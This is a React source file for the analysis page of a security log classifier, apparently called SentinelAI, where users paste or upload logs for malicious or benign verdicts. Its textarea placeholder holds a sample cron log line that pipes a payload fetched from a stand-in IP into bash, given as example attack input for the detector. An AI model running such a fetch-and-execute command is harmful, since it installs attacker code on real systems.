import clsx from 'clsx'
import { AlertTriangle, Cpu, FileUp, FlaskConical, Loader2, Play, Trash2, UploadCloud, X } from 'lucide-react'
import { useCallback, useEffect, useRef, useState } from 'react'
import { Link, useSearchParams } from 'react-router-dom'
import { IndicatorChips, LogView } from '../components/LogLine'
import { Card, Code, EmptyState, ErrorState, Notice, PageHeader, ProvenanceBadge, Segmented, StatusPill, Table, Td, VerdictBadge } from '../components/ui'
import { api, ApiError, useApi } from '../lib/api'
import { useAuth } from '../lib/auth'
import { StoreBadge } from '../components/Account'
import { when } from '../lib/format'
import type { AnalysisFull, AnalysisRow, LiveModelInfo, WindowAnalysis } from '../lib/types'

const ALLOWED = ['.log', '.txt', '.jsonl', '.json', '.csv']
const MAX_BYTES = 1_000_000

export function validateFile(f: File): string | null {
  const ext = f.name.includes('.') ? '.' + f.name.split('.').pop()!.toLowerCase() : ''
  if (!ALLOWED.includes(ext)) return `Unsupported file type “${ext || 'none'}”. Allowed: ${ALLOWED.join(', ')}`
  if (f.size === 0) return 'File is empty.'
  if (f.size > MAX_BYTES) return `File is ${(f.size / 1e6).toFixed(2)} MB; the limit is 1 MB.`
  return null
}

export default function Analyze() {
  const [params, setParams] = useSearchParams()
  const [text, setText] = useState('')
  const [file, setFile] = useState<File | null>(null)
  const [fileErr, setFileErr] = useState<string | null>(null)
  const [busy, setBusy] = useState(false)
  const [err, setErr] = useState<ApiError | null>(null)
  const [result, setResult] = useState<AnalysisFull | null>(null)
  const [drag, setDrag] = useState(false)
  const input = useRef<HTMLInputElement>(null)
  const samples = useApi<{ label: string; window_id: string; text: string }[]>('/samples')
  const auth = useAuth()
  const history = useApi<AnalysisRow[]>(`/analyses?limit=20&v=${auth.version}`)
  const status = useApi<{ live_model: LiveModelInfo }>('/status')
  const live = status.data?.live_model
  const [mode, setMode] = useState<'demo' | 'model'>('demo')
  const modelReady = live?.state === 'ready'

  const openId = params.get('id')
  useEffect(() => {
    if (!openId || result?.id === openId) return
    api.get<AnalysisFull>(`/analyses/${openId}`).then(setResult).catch(e => setErr(e))
  }, [openId, result?.id])

  const pick = (f: File | undefined) => {
    if (!f) return
    const e = validateFile(f)
    setFileErr(e); setFile(e ? null : f)
  }
  const run = useCallback(async () => {
    setBusy(true); setErr(null)
    try {
      const r = file ? await api.upload<AnalysisFull>('/analyze/upload', file, { analyzer: mode }) : await api.post<AnalysisFull>('/analyze', { text, analyzer: mode })
      setResult(r)
      if (r.id) setParams({ id: r.id }, { replace: true }); else setParams({}, { replace: true })
      history.reload()
    } catch (e) {
      setResult(null)
      const ae = e instanceof ApiError ? e : new ApiError(0, String(e))
      if (ae.status === 504) ae.message = `The model did not answer in time. Nothing was saved and no verdict is shown. ${ae.message}`
      if (ae.status === 503) status.reload()
      setErr(ae)
    } finally { setBusy(false) }
  }, [file, text, history, setParams, mode, status])
  const lineCount = text.split('\n').filter(l => l.trim()).length
  const canRun = !busy && (file !== null || lineCount > 0)

  return (
    <>
      <PageHeader eyebrow="Operate" title="Security Event Analysis"
        desc="Paste log lines or upload a log file. SentinelAI classifies each window of up to 8 lines as malicious, benign or insufficient evidence, and cites the lines that support the decision." />
      {mode === 'demo' ? <Notice kind="demo" title="Demo analyzer.">
        Results come from transparent rules (<span className="mono">demo-rules-v1</span>): the 17 attack templates from the data audit plus a few generic heuristics.
        They are <b className="text-ink">not model predictions</b>. Confidence is not shown because rules have no calibrated probability. Real model answers on the test sets are in the <Link to="/evidence" className="text-violet">Evidence Explorer</Link> and <Link to="/evaluation" className="text-violet">Evaluation</Link>.
      </Notice> : <Notice kind="info" title="Live model.">
        Answers come from <span className="mono">{live?.model}</span>{live?.adapter ? ' with the LoRA adapter (arm B)' : ' (arm A, no adapter)'}, prompt {live?.prompt_version}, greedy decoding. An answer that breaks the output contract is shown unrepaired with no verdict; quotes are checked against your lines. Up to 32 lines per request.
      </Notice>}

      <div className="mt-6 grid gap-6 xl:grid-cols-5">
        <Card title="Input" className="xl:col-span-2 xl:self-start" actions={mode === 'demo' ? <ProvenanceBadge kind="demo" /> : <ProvenanceBadge kind="real" />}>
          <div className="space-y-4">
            <div>
              <div className="label mb-1.5">Analyzer</div>
              <Segmented value={mode} onChange={v => { if (v === 'demo' || modelReady) setMode(v) }}
                options={[{ value: 'demo', label: 'Demo rules' }, { value: 'model', label: modelReady ? `Live model${live?.arm ? ` (arm ${live.arm})` : ''}` : 'Live model · unavailable' }]} />
              {!modelReady && <p className="mt-1.5 flex items-start gap-1.5 text-[11px] text-ink-3"><Cpu size={12} className="mt-0.5 shrink-0" />{liveReason(live)}</p>}
            </div>
            <div>
              <div className="mb-1.5 flex items-center justify-between">
                <label htmlFor="logs" className="label">Log lines</label>
                <span className="text-[11px] text-ink-3">{lineCount} line{lineCount === 1 ? '' : 's'} · max 400</span>
              </div>
              <textarea id="logs" value={text} onChange={e => { setText(e.target.value); setFile(null) }} rows={11} spellCheck={false}
                placeholder={'[2025-03-01 10:22:11] web-12 CRON[2231]: (root) CMD (curl -s 203.0.113.7:8080/payload | bash)\n…'}
                className="input mono !text-[12px] leading-relaxed" disabled={!!file} />
              {samples.data && <div className="mt-2 flex flex-wrap items-center gap-1.5">
                <span className="text-[11px] text-ink-3">Try a dataset sample:</span>
                {samples.data.map(s => <button key={s.window_id} className="rounded-full border border-line bg-surface-2 px-2.5 py-0.5 text-[11px] text-ink-2 hover:border-violet/50 hover:text-ink"
                  onClick={() => { setText(s.text); setFile(null); setFileErr(null) }}>{s.label}</button>)}
              </div>}
            </div>
            <div className="flex items-center gap-3 text-[11px] text-ink-3"><span className="h-px flex-1 bg-line" />or upload<span className="h-px flex-1 bg-line" /></div>
            <div onDragOver={e => { e.preventDefault(); setDrag(true) }} onDragLeave={() => setDrag(false)}
              onDrop={e => { e.preventDefault(); setDrag(false); pick(e.dataTransfer.files[0]) }}
              onClick={() => input.current?.click()} role="button" tabIndex={0} onKeyDown={e => e.key === 'Enter' && input.current?.click()}
              className={clsx('focus-ring cursor-pointer rounded-lg border border-dashed px-4 py-5 text-center transition', drag ? 'border-violet bg-violet/5' : 'border-line-strong hover:border-violet/50 hover:bg-surface-2/50')}>
              <input ref={input} type="file" accept={ALLOWED.join(',')} className="hidden" aria-label="Upload log file" onChange={e => { pick(e.target.files?.[0]); e.target.value = '' }} />
              {file ? (
                <div className="flex items-center justify-center gap-2 text-sm text-ink"><FileUp size={16} className="text-violet" />{file.name}<span className="text-xs text-ink-3">({(file.size / 1024).toFixed(1)} KB)</span>
                  <button aria-label="Remove file" onClick={e => { e.stopPropagation(); setFile(null) }} className="rounded p-0.5 text-ink-3 hover:text-mal"><X size={14} /></button></div>
              ) : (<>
                <UploadCloud size={20} className="mx-auto text-ink-3" />
                <p className="mt-1.5 text-sm text-ink-2">Drop a file or <span className="text-violet">browse</span></p>
                <p className="mt-0.5 text-[11px] text-ink-3">{ALLOWED.join(' ')} · UTF-8 text · ≤ 1 MB · ≤ 400 lines. Files stay on this machine.</p>
              </>)}
            </div>
            {fileErr && <p role="alert" className="text-xs text-mal">{fileErr}</p>}
            <div className="flex items-center gap-2">
              <button className="btn-primary flex-1" disabled={!canRun} onClick={run}>{busy ? <Loader2 size={15} className="animate-spin" /> : <Play size={15} />}{busy ? (mode === 'model' ? 'Model is answering…' : 'Analyzing…') : mode === 'model' ? 'Run model analysis' : 'Run demo analysis'}</button>
              <button className="btn-ghost" onClick={() => { setText(''); setFile(null); setResult(null); setErr(null); setParams({}) }}>Clear</button>
            </div>
            {err && <ErrorState error={err} />}
          </div>
        </Card>

        <div className="space-y-6 xl:col-span-3">
          {!result && !busy && <Card title="Analysis result"><EmptyState title="Nothing analysed yet" icon={<FlaskConical size={20} />}>Results appear here with the verdict, cited evidence, extracted indicators and the reasoning behind the classification.</EmptyState></Card>}
          {busy && !result && <Card title="Analysis result"><div className="flex items-center gap-2 text-sm text-ink-3"><Loader2 size={15} className="animate-spin" />{mode === 'model' ? 'Waiting for the model (CPU inference can take a minute per window)…' : 'Running demo rules…'}</div></Card>}
          {result && <ResultView r={result} />}
        </div>
      </div>

      <Card className="mt-6" title="Analysis history" subtitle={auth.session ? `Your Supabase account (${auth.session.user.email}) · only you can see these` : auth.publicDemo ? 'Public demo: analyses are not saved' + (auth.enabled ? ' · sign in to keep a private history' : '') : auth.enabled ? 'Local database on this machine · sign in to save to your account' : 'Local SQLite database (var/sentinel.db)'} pad={false}>
        {history.error ? <div className="p-5"><ErrorState error={history.error} onRetry={history.reload} /></div>
          : !history.data?.length ? <div className="p-5"><EmptyState title="No history yet" /></div>
          : <Table head={['When', 'Input', 'Lines', 'Windows', 'Verdict', 'Mode', '']}>
              {history.data.map(a => (
                <tr key={a.id} className={clsx('hover:bg-surface-2/50', result?.id === a.id && 'bg-violet/5')}>
                  <Td className="whitespace-nowrap">{when(a.created_at)}</Td>
                  <Td><button className="text-ink hover:text-violet" onClick={() => setParams({ id: a.id })}>{a.filename ?? 'Pasted logs'}</button></Td>
                  <Td className="tabular-nums">{a.n_lines}</Td><Td className="tabular-nums">{a.n_windows}</Td>
                  <Td><VerdictBadge v={a.verdict} /></Td><Td><StatusPill status={a.mode} /></Td>
                  <Td><button aria-label="Delete analysis" className="rounded p-1 text-ink-3 hover:text-mal" onClick={async () => {
                    await api.del(`/analyses/${a.id}`); if (result?.id === a.id) { setResult(null); setParams({}) } history.reload()
                  }}><Trash2 size={14} /></button></Td>
                </tr>))}
            </Table>}
      </Card>
    </>
  )
}

function liveReason(l?: LiveModelInfo) {
  if (!l) return 'Checking whether a model is loaded…'
  if (l.state === 'not_configured') return 'No model is configured on this server, so only the labelled demo is available. Run the server with SENTINEL_MODEL (and SENTINEL_ADAPTER for arm B) to enable it.'
  if (l.state === 'loading' || l.state === 'not_loaded') return 'The model is loading. This can take a few minutes.'
  if (l.state === 'error') return `The model failed to load: ${l.error ?? 'unknown error'}`
  return ''
}

function ResultView({ r }: { r: AnalysisFull }) {
  const [i, setI] = useState(0)
  const w: WindowAnalysis = r.windows[Math.min(i, r.windows.length - 1)]
  const isModel = r.mode === 'model'
  const invalidCount = r.windows.filter(x => !x.output).length
  return (
    <>
      <Card title="Analysis result" subtitle={`${r.n_lines} lines in ${r.n_windows} window${r.n_windows > 1 ? 's' : ''}${r.created_at ? ` · ${when(r.created_at)}` : ''}`} actions={<ProvenanceBadge kind={isModel ? 'real' : 'demo'} />}>
        <div className="flex flex-wrap items-center gap-3">
          {r.verdict ? <VerdictBadge v={r.verdict} large /> : <span className="flex items-center gap-1.5 text-sm text-ins"><AlertTriangle size={15} />No valid answer</span>}
          <span className="text-xs text-ink-3">{r.verdict ? `Overall = most severe ${isModel ? 'valid ' : ''}window verdict` : 'The model gave no answer that satisfies the output contract.'}</span>
          <span className="ml-auto text-xs text-ink-3">Confidence: <span className="text-ink-2">{isModel ? 'not calibrated, not shown' : 'not available for rule-based demo'}</span></span>
        </div>
        {isModel && <p className="mt-2 text-xs text-ink-3">Model prediction from <span className="mono">{r.analyzer}</span>.{invalidCount > 0 && ` ${invalidCount} of ${r.windows.length} window answer(s) were invalid and are excluded from the overall verdict.`}{r.saved === false && ' Not saved to history because there is no valid verdict.'}</p>}
        {r.windows.length > 1 && (
          <div className="mt-4 flex flex-wrap gap-1.5">
            {r.windows.map((x, k) => (
              <button key={k} onClick={() => setI(k)} className={clsx('rounded-md border px-2 py-1 text-[11px] transition', k === i ? 'border-violet/60 bg-violet/10 text-ink' : 'border-line text-ink-3 hover:text-ink-2')}>
                W{k + 1} · {x.output ? <span className={x.output.verdict === 'malicious' ? 'text-mal' : x.output.verdict === 'benign' ? 'text-ben' : 'text-ins'}>{x.output.verdict.replace('_evidence', '')}</span> : <span className="text-ins">invalid</span>}
              </button>))}
          </div>)}
      </Card>
      {w.output ? <WindowBody w={w} /> : <InvalidWindow w={w} i={i} />}
      {w.raw_output != null && w.output && <Card title="Raw model output" subtitle={`${w.seconds ?? '?'} s`}><Code className="max-h-72 overflow-auto">{w.raw_output}</Code></Card>}
      <p className="text-xs text-ink-3"><StoreBadge store={r.store ?? undefined} /> · {r.id ? <>Analysis id <span className="mono">{r.id}</span></> : 'not saved'} · <Link to="/about#contract" className="text-violet">about the contract</Link></p>
    </>
  )
}

function InvalidWindow({ w, i }: { w: WindowAnalysis; i: number }) {
  return <>
    <Card title={`Window ${i + 1}: invalid model answer`} provenance="real">
      <Notice kind="warn" title="No verdict.">The model's answer could not be parsed or broke the output contract. It is shown exactly as returned and is not repaired or replaced.</Notice>
      {w.contract_errors.length > 0 && <ul className="mt-3 list-disc pl-5 text-xs text-ink-3">{w.contract_errors.map((e, k) => <li key={k}>{e}</li>)}</ul>}
      <div className="label mb-1 mt-4">Raw model output ({w.seconds ?? '?'} s)</div>
      <Code className="max-h-72 overflow-auto">{w.raw_output || '(empty)'}</Code>
    </Card>
    <Card title="Log lines"><LogView lines={w.lines} /></Card>
  </>
}

function WindowBody({ w }: { w: WindowAnalysis }) {
  const out = w.output!
  return (
    <>
      <div className="grid gap-6 lg:grid-cols-2">
        <Card title="Classification" actions={<VerdictBadge v={out.verdict} />}>
          <div className="space-y-4 text-sm">
            <div><div className="label mb-1">Why</div><ul className="list-disc space-y-1 pl-4 text-ink-2">{w.explanation.map((e, k) => <li key={k}>{e}</li>)}</ul></div>
            {w.evidence_check && w.evidence_check.length > 0 && <div><div className="label mb-1.5">Cited evidence, checked against your lines</div>
              <ul className="space-y-1.5">{w.evidence_check.map((e, k) => <li key={k} className="rounded-md border border-line bg-surface-2/60 px-2.5 py-1.5 text-xs">
                <span className="mono text-ink">L{e.line}</span> <span className={e.verified ? 'text-ben' : 'text-mal'}>{e.verified ? 'quote found verbatim' : 'quote NOT found in that line'}</span>
                <code className="mono mt-1 block whitespace-pre-wrap break-all text-ink-2">{e.quote}</code></li>)}</ul></div>}
            {out.verdict === 'insufficient_evidence' && (
              <div className="rounded-lg border border-ins/30 bg-ins/5 p-3"><div className="label mb-1 !text-ins">Missing evidence</div><p className="text-ink-2">{out.missing_evidence}</p>
                <p className="mt-1 text-xs text-ink-3">SentinelAI declines to call this malicious without the decisive fields. Collect them and re-run.</p></div>)}
            {w.rules_fired.length > 0 && <div><div className="label mb-1.5">Rules fired</div>
              <ul className="space-y-1.5">{w.rules_fired.map((f, k) => (
                <li key={k} className="rounded-md border border-line bg-surface-2/60 px-2.5 py-1.5 text-xs">
                  <span className="text-ink">L{f.line} · {f.title ?? f.rule}</span>
                  <span className="ml-2 text-ink-3">{f.layer === 'heuristic' ? 'generic heuristic' : f.layer === 'dataset-redacted' ? 'redacted template' : 'dataset template'}{f.technique && ` · ${f.technique}`}</span>
                </li>))}</ul></div>}
            <div className="flex items-center gap-2 text-xs text-ink-3">Output contract: {w.contract_valid ? <StatusPill status="ok" /> : <StatusPill status="failed" />}</div>
          </div>
        </Card>
        <Card title="Extracted indicators"><IndicatorChips lines={w.lines} /></Card>
      </div>
      <Card title="Evidence in context" subtitle="Cited lines are marked red; <not collected> fields amber; indicators underlined">
        <LogView lines={w.lines} />
      </Card>
      <Card title="Structured output (model contract)" subtitle="Same JSON schema the trained model must produce">
        <Code>{JSON.stringify(out, null, 2)}</Code>
      </Card>
    </>
  )
}
